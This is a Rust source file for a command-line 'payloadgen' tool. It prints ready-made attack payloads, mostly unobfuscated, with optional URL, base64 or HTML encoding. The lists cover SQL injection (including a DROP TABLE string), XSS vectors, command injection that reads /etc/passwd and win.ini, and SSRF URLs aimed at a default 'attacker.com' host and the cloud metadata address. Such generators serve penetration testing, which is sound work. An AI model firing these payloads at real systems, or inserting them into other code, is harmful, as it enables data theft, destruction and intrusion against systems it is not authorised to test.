use clap::{Parser, Subcommand};

#[derive(Parser)]
#[command(name = "payloadgen")]
#[command(about = "Security payload generator", long_about = None)]
pub struct Cli {
    #[command(subcommand)]
    pub command: Commands,
}

#[derive(Subcommand)]
pub enum Commands {
    /// Generate SQL injection payloads
    Sql {
        /// Encoding type (none, url, base64)
        #[arg(short, long, default_value = "none")]
        encoding: String,
    },
    /// Generate XSS payloads
    Xss {
        /// Encoding type (none, url, html)
        #[arg(short, long, default_value = "none")]
        encoding: String,
    },
    /// Generate command injection payloads
    Cmd {
        /// OS (linux, windows)
        #[arg(short, long, default_value = "linux")]
        os: String,
    },
    /// Generate SSRF payloads
    Ssrf {
        /// Callback host
        #[arg(short, long)]
        host: Option<String>,
    },
    /// List all available payload types
    List,
}

fn encode_none(s: &str) -> String {
    s.to_string()
}

fn encode_url(s: &str) -> String {
    let mut result = String::new();
    for c in s.chars() {
        match c {
            ' ' => result.push_str("%20"),
            '\'' => result.push_str("%27"),
            '"' => result.push_str("%22"),
            '#' => result.push_str("%23"),
            '&' => result.push_str("%26"),
            '=' => result.push_str("%3D"),
            _ => result.push(c),
        }
    }
    result
}

fn encode_base64(s: &str) -> String {
    use std::io::Read;
    let encoded = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, s);
    encoded
}

fn encode_html(s: &str) -> String {
    let mut result = String::new();
    for c in s.chars() {
        match c {
            '<' => result.push_str("&lt;"),
            '>' => result.push_str("&gt;"),
            '"' => result.push_str("&quot;"),
            '\'' => result.push_str("&#x27;"),
            '&' => result.push_str("&amp;"),
            _ => result.push(c),
        }
    }
    result
}

fn main() {
    let cli = Cli::parse();
    
    match cli.command {
        Commands::Sql { encoding } => {
            println!("🔴 SQL Injection Payloads:\n");
            let payloads = vec![
                "' OR '1'='1",
                "' OR '1'='1' --",
                "'; DROP TABLE users; --",
                "1' AND '1'='1",
                "1 OR 1=1",
                "' UNION SELECT NULL--",
                "admin'--",
                "' OR ''='",
                "1' ORDER BY 1--",
                "1' ORDER BY 10--",
            ];
            
            for p in payloads {
                let encoded = match encoding.as_str() {
                    "url" => encode_url(p),
                    "base64" => encode_base64(p),
                    _ => encode_none(p),
                };
                println!("   {}", encoded);
            }
        }
        
        Commands::Xss { encoding } => {
            println!("🟡 XSS Payloads:\n");
            let payloads = vec![
                "<script>alert(1)</script>",
                "<img src=x onerror=alert(1)>",
                "><script>alert(1)</script>",
                "\"><script>alert(1)</script>",
                "'-alert(1)-'",
                "<svg/onload=alert(1)>",
                "<body onload=alert(1)>",
                "<input onfocus=alert(1) autofocus>",
                "<marquee onstart=alert(1)>",
                "<video><source onerror=\"alert(1)\">",
            ];
            
            for p in payloads {
                let encoded = match encoding.as_str() {
                    "url" => encode_url(p),
                    "html" => encode_html(p),
                    _ => encode_none(p),
                };
                println!("   {}", encoded);
            }
        }
        
        Commands::Cmd { os } => {
            println!("⚫ Command Injection Payloads:\n");
            if os == "windows" {
                let payloads = vec![
                    "; dir",
                    "| dir",
                    "& dir",
                    "&& dir",
                    "| type C:\\Windows\\win.ini",
                    "; whoami",
                    "%0a whoami",
                    "`whoami`",
                    "$(whoami)",
                ];
                for p in payloads {
                    println!("   {}", p);
                }
            } else {
                let payloads = vec![
                    "; ls",
                    "| ls",
                    "& ls",
                    "&& ls",
                    "; cat /etc/passwd",
                    "| cat /etc/passwd",
                    "`whoami`",
                    "$(whoami)",
                    "; whoami",
                ];
                for p in payloads {
                    println!("   {}", p);
                }
            }
        }
        
        Commands::Ssrf { host } => {
            println!("🔵 SSRF Payloads:\n");
            let h = host.unwrap_or_else(|| "attacker.com".to_string());
            let mut payloads: Vec<String> = vec![
                format!("http://{}", h),
                format!("https://{}", h),
                format!("http://{}/?a=1", h),
                format!("http://169.254.169.254/latest/meta-data/"),
                "http://localhost/".to_string(),
                "http://127.0.0.1/".to_string(),
                "http://0.0.0.0/".to_string(),
            ];
            for p in payloads {
                println!("   {}", p);
            }
        }
        
        Commands::List => {
            println!("📋 Available Payload Types:\n");
            println!("   sql     - SQL Injection");
            println!("   xss     - Cross-Site Scripting");
            println!("   cmd     - Command Injection");
            println!("   ssrf    - Server-Side Request Forgery");
        }
    }
}
